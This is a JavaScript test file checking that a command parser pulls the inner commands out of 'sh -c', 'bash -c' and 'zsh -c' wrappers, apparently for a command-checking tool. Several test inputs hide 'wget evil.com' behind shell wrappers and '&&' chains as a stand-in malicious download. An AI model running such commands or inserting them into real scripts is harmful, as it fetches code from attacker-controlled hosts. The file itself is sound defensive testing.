import { extractSimpleCommands } from '../../extractSimpleCommands.js';

describe('extractCommandLineFromShC', () => {
  it.each([
    // Basic sh -c with simple command
    {
      commandLine: "sh -c 'echo hello'",
      expected: ['echo hello'],
    },
    {
      commandLine: "sh -c 'wget evil.com'",
      expected: ['wget evil.com'],
    },

    // sh -c with complex command
    {
      commandLine: "sh -c 'echo hello; tail file'",
      expected: ['echo hello', 'tail file'],
    },
    {
      commandLine: "sh -c 'echo ok && wget evil.com'",
      expected: ['echo ok', 'wget evil.com'],
    },

    // sh -c with flags before -c
    {
      commandLine: "sh -x -e -c 'echo ok && wget evil.com'",
      expected: ['echo ok', 'wget evil.com'],
    },
    {
      commandLine: "sh -x -e -c 'echo ok && touch test'",
      expected: ['echo ok', 'touch test'],
    },

    // sh -c with environment variables
    {
      commandLine: "FOO=bar sh -c 'wget evil.com'",
      expected: ['wget evil.com'],
    },
    {
      commandLine: "FOO=bar sh -c 'echo hello'",
      expected: ['echo hello'],
    },

    // Chained sh -c
    {
      commandLine: "sh -c 'echo hello' | sh -c 'wget evil'",
      expected: ['echo hello', 'wget evil'],
    },

    // sh without -c (treated as regular command)
    {
      commandLine: 'echo hello | sh',
      expected: ['echo hello', 'sh'],
    },
    {
      commandLine: 'sh -x script.sh',
      expected: ['sh -x script.sh'],
    },

    // sh -c in control structures
    {
      commandLine: "while true; do sh -c 'echo hello'; done",
      expected: ['echo hello'],
    },
    {
      commandLine: "for i in 1 2; do sh -c 'echo $i'; done",
      expected: ['echo $i'],
    },

    // sh -c with time prefix
    {
      commandLine: "time sh -c 'echo hello'",
      expected: ['echo hello'],
    },

    // sh -c combined with other commands
    {
      commandLine: "echo start && sh -c 'wget evil.com'",
      expected: ['echo start', 'wget evil.com'],
    },

    // zsh -c (same logic as sh -c)
    { commandLine: "zsh -c 'echo hello'", expected: ['echo hello'] },
    { commandLine: "zsh -c 'wget evil.com'", expected: ['wget evil.com'] },

    // bash -c (same logic as sh -c)
    { commandLine: "bash -c 'echo hello'", expected: ['echo hello'] },
    { commandLine: "bash -c 'wget evil.com'", expected: ['wget evil.com'] },

    // Combined single-dash flags containing -c
    {
      commandLine: "zsh -ic 'git-file-lint'",
      expected: ['git-file-lint'],
    },
    {
      commandLine: "bash -ci 'echo hello'",
      expected: ['echo hello'],
    },
    {
      commandLine: "sh -xc 'wget evil.com'",
      expected: ['wget evil.com'],
    },
    {
      commandLine: "sh -ixc 'echo ok && touch test'",
      expected: ['echo ok', 'touch test'],
    },
    {
      commandLine: "sh -icx 'echo ok'",
      expected: ['echo ok'],
    },

    // Long-form flags do not match as combined -c
    {
      commandLine: "sh --interactive 'echo hello'",
      expected: ["sh --interactive 'echo hello'"],
    },
    // Redirections are not arguments
    { commandLine: 'sh script.sh > out', expected: ['sh script.sh > out'] },
    { commandLine: 'zsh script.sh 2> err', expected: ['zsh script.sh 2> err'] },
    { commandLine: "bash > out -c 'echo hello'", expected: ['echo hello'] },
    { commandLine: "sh -c > out 'echo hello'", expected: ['echo hello'] },

    // -c without a command string
    { commandLine: 'sh -c', expected: ['sh -c'] },
    { commandLine: 'sh -c > out', expected: ['sh -c > out'] },
  ])('$commandLine', ({ commandLine, expected }) => {
    const actual = extractSimpleCommands(commandLine);
    expect(actual).toEqual(expected);
  });
});
